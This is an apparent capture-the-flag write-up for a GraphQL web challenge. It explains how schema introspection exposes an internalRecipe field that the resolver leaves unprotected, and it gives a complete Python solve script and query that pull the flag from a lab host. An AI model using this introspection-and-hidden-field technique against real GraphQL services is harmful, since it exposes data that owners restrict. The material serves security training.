# Flour & Ember — GraphQL introspection write-up

- **Category:** Web
- **Endpoint:** /graphql
- **Flag:** BlackHatIndia{intr0sp3ct_thy_s3lf_gr4phql_1a30ef07}

## Finding

The public menu query exposes prices and calories, while GraphQL introspection reveals the Pastry object also has an internalRecipe field. Its description says it is staff-only, but the resolver does not enforce that restriction.

## Reproduce

The following standalone script uses only Python’s standard library. Save it as flour_ember_solve.py, then run:

~~~sh
python3 flour_ember_solve.py
# Or supply the current lab base URL:
python3 flour_ember_solve.py --base https://YOUR-LIVE-HOST
~~~

The default hostname is the lab used during the solve and may have expired.

~~~python
#!/usr/bin/env python3
import argparse
import json
import os
import re
import urllib.request

DEFAULT_BASE = "https://l-4fcbf677cada44d9-8080.cb917a97.tb7.in"

INTROSPECTION_QUERY = """
{
  __type(name: "Pastry") {
    fields {
      name
      description
    }
  }
}
"""

MENU_QUERY = """
{
  bakery { name city since }
  pastries { name price kcal vegan internalRecipe }
}
"""

def graphql(base, query):
    payload = json.dumps({"query": query}).encode()
    request = urllib.request.Request(
        base.rstrip("/") + "/graphql",
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(request, timeout=15) as response:
        return json.load(response)

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "--base",
        default=os.environ.get("BASE_URL", DEFAULT_BASE),
        help="live challenge base URL (without /graphql)",
    )
    args = parser.parse_args()
    base = args.base.rstrip("/")

    schema = graphql(base, INTROSPECTION_QUERY)
    fields = schema.get("data", {}).get("__type", {}).get("fields", [])
    print("Pastry fields:")
    for field in fields:
        print(f"  {field['name']}: {field.get('description') or ''}")

    result = graphql(base, MENU_QUERY)
    if result.get("errors"):
        raise SystemExit("GraphQL error: " + json.dumps(result["errors"]))

    print("\nMenu response:")
    print(json.dumps(result, indent=2))
    match = re.search(r"BlackHatIndia\{[^}]+\}", json.dumps(result))
    if match:
        print("\nFlag:", match.group(0))
    else:
        raise SystemExit("No flag found; check that the lab URL is live.")

if __name__ == "__main__":
    main()
~~~

The decisive query is:

~~~graphql
{ pastries { name price kcal vegan internalRecipe } }
~~~

It returned the flag in the internalRecipe value for each pastry; no authentication or schema changes were needed.
